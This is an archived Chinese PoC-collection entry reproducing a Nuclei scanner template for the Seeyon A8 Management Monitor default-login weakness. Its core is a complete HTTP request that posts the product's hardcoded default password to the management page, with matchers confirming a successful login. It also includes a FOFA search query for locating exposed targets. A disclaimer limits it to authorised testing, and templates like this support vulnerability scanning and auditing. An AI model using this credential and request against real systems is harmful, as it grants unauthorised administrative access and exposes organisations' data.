---
title: 'seeyon-monitor-default-login: Seeyon A8 Management Monitor - Default Login'
cve: ''
severity: 高危
type: ''
vendor: 致远
product: Seeyon A8 Management Monitor
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/seeyon/seeyon-monitor-default-login.yaml
biupoc_url: https://poc.biu.life/ti/aDvOLXEJJBNZMr4MurAZm4PRKVvc2VosGDTdY1hzSIu_rNol85nIKlLs71rRd9MF2223PaTGcOQZAAJJaioulAQP29276rYDnLt724HzOE7IKRJ0zw
references:
- https://s4e.io/tools/seeyon-a8-management-monitor-default-login-scanner
- https://github.com/zan8in/afrog/blob/main/v2/pocs/afrog-pocs/default-pwd/seeyon-a8-management-monitor-default-password.yaml
- https://www.cnblogs.com/AtesetEnginner/p/12106741.html
- https://www.hackjie.com/docs/3291.html
- https://s4e.io/tools/seeyon-oa-a8-default-login-scanner
- https://github.com/SleepingBag945/dddd/releases
- https://mygit.osfipin.com/release/121573780
- https://blog.csdn.net/qq_33840251/article/details/128773864
---

# seeyon-monitor-default-login: Seeyon A8 Management Monitor - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/aDvOLXEJJBNZMr4MurAZm4PRKVvc2VosGDTdY1hzSIu_rNol85nIKlLs71rRd9MF2223PaTGcOQZAAJJaioulAQP29276rYDnLt724HzOE7IKRJ0zw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Seeyon A8 Management Monitor
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Seeyon OA A8-m has status monitoring page information leakage. Attackers can obtain sensitive information such as website paths and user names for further attacks. Attackers can use this vulnerability to directly enter the application system or management system to conduct system, web page, data tampering and deletion, illegally obtaining system and user data, and may even cause the server to collapse.

## PoC

```yaml
id: seeyon-monitor-default-login

info:
  name: Seeyon A8 Management Monitor - Default Login
  author: SleepingBag945
  severity: high
  description: |
    Seeyon OA A8-m has status monitoring page information leakage. Attackers can obtain sensitive information such as website paths and user names for further attacks. Attackers can use this vulnerability to directly enter the application system or management system to conduct system, web page, data tampering and deletion, illegally obtaining system and user data, and may even cause the server to collapse.
  reference:
    - http://wiki.peiqi.tech/wiki/oa/%E8%87%B4%E8%BF%9COA/%E8%87%B4%E8%BF%9COA%20A8%20status.jsp%20%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.html
    - https://github.com/zan8in/afrog/blob/main/v2/pocs/afrog-pocs/default-pwd/seeyon-a8-management-monitor-default-password.yaml
  metadata:
    verified: true
    max-request: 1
    fofa-query: app="致远互联-OA"
  tags: seeyon,oa,default-login,vuln

http:
  - raw:
      - |
        POST /seeyon/management/index.jsp HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        password=WLCCYBD%40SEEYON

    host-redirects: true
    max-redirects: 2

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "<title>A8 Management Monitor</title>"
          - "Connection Pooling"
        condition: and

      - type: status
        status:
          - 200
# digest: 490a0046304402203c4188cbe58869fa3d5786201d78f686786e881577d38668fb20ccdcff5c5603022078d5749318ae0abdc63536fd62da445f3da86e5b12fe59d49026a4b314dc0650:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_seeyon-monitor-default-login-seeyon-a8-management-monitor-default-login.yaml`](../../pocs/2025/2025_seeyon-monitor-default-login-seeyon-a8-management-monitor-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/seeyon/seeyon-monitor-default-login.yaml
- https://s4e.io/tools/seeyon-a8-management-monitor-default-login-scanner
- https://github.com/zan8in/afrog/blob/main/v2/pocs/afrog-pocs/default-pwd/seeyon-a8-management-monitor-default-password.yaml
- https://www.cnblogs.com/AtesetEnginner/p/12106741.html
- https://www.hackjie.com/docs/3291.html
- https://s4e.io/tools/seeyon-oa-a8-default-login-scanner
- https://github.com/SleepingBag945/dddd/releases
- https://mygit.osfipin.com/release/121573780
- https://blog.csdn.net/qq_33840251/article/details/128773864
